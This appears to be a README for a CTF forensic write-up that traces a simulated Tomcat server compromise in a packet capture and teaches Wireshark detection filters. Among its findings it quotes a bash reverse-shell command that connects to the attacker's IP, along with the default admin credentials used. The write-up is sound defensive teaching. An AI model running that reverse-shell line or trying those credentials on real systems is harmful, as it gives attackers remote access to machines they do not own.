

# Web Server Breach Analysis

This repository contains my detailed **Capture The Flag (CTF) forensic investigation** write-up.
The challenge simulated a **real-world web server compromise**, where I analyzed network traffic (`.pcap`) to trace an attacker’s steps.

Along the way, I also documented **practical Wireshark filters** that can be used for detecting suspicious activity — making this write-up both a solution and an educational guide for anyone learning **network forensics**.

---

## 📂 Scenario

A SIEM flagged unusual activity on a web server handling sensitive financial data. A packet capture (`pcap`) was provided, and my task was to:

1. Identify the attacker’s IP.
2. Trace scanning and enumeration behaviour.
3. Detect brute-force attempts.
4. Spot reverse shell deployment.
5. Uncover persistence mechanisms.

---

## 🛠️ Tools Used

* **Wireshark** – for packet capture analysis
* **OSINT (iplocation.net)** – for IP geolocation
* **CTF forensic mindset** – attacker → defender thinking

---

## 🎯 Key Findings

* **Attacker IP**: `14.0.0.120` (China)
* **Admin Panel Port**: `8080`
* **Enumeration Tool**: Gobuster (from `User-Agent` header)
* **Discovered Directory**: `/manager`
* **Credentials Used**: `admin : tomcat`
* **Malicious Upload**: `JXQOZY.war` (reverse shell)
* **Persistence Command**:

  ```bash
  /bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'
  ```

---

## 📘 Educational Section – Wireshark Filters

Below are some **essential Wireshark filters** I used during the analysis.
Each filter is explained so beginners can follow along.

### 🔍 Detecting Port Scans

```wireshark
tcp.flags == 0x002 and tcp.window_size > 1024
```

* Shows **SYN packets** (scanning attempts).
* Helps spot port scanning behaviour by filtering initial connection attempts.

### 🔍 Finding Open Ports (SYN/ACK)

```wireshark
tcp.flags == 0x012
```

* Displays responses from the server confirming **open ports**.
* Useful for identifying which services were discovered by the attacker.

### 🔍 Filtering HTTP Traffic on a Specific Port

```wireshark
tcp.port == 8080 and http
```

* Focuses on HTTP traffic over port `8080`.
* Perfect for confirming if the **admin panel** is accessible.

### 🔍 Detecting Enumeration Tools (User-Agent)

```wireshark
http.user_agent
```

* Shows all HTTP traffic with a User-Agent header.
* Helps identify automated scanners like **Gobuster**, **DirBuster**, etc.

### 🔍 Spotting Directory Enumeration Results

```wireshark
http.response and http.response.code != 404
```

* Filters out failed attempts (404 errors).
* Leaves behind valid directories or files found by the attacker.

### 🔍 Tracking Brute-Force Attempts

```wireshark
http.authorization
```

* Captures traffic with login attempts.
* Reveals usernames and passwords sent in cleartext (Basic Auth).

### 🔍 Detecting File Uploads

```wireshark
http.request.method == POST
```

* Filters for HTTP POST requests.
* Useful for spotting file uploads (like webshells).

---

## 🚩 Lessons Learned

This CTF reinforced the **attack chain mindset**:

1. Recon → Scanning
2. Enumeration → Directory discovery
3. Brute-force → Credential access
4. Exploitation → Reverse shell
5. Persistence → Maintaining access

💡 Takeaway: **Wireshark + smart filters = powerful forensics toolkit.**

---

## 📚 How to Use This Repo

* Beginners: Learn how to apply **Wireshark filters** in real-world investigations.
* Blue Teamers: See attacker tradecraft in action and practice detection.
* CTF Players: Use the write-up as a reference for forensic challenges.



---

✍️ Authored by [**Emmanuel Adegbite**](https://LinkedIn.com/in/thedamilare)
\#CyberSecurity #CTF #Forensics #Wireshark #BlueTeam #IncidentResponse
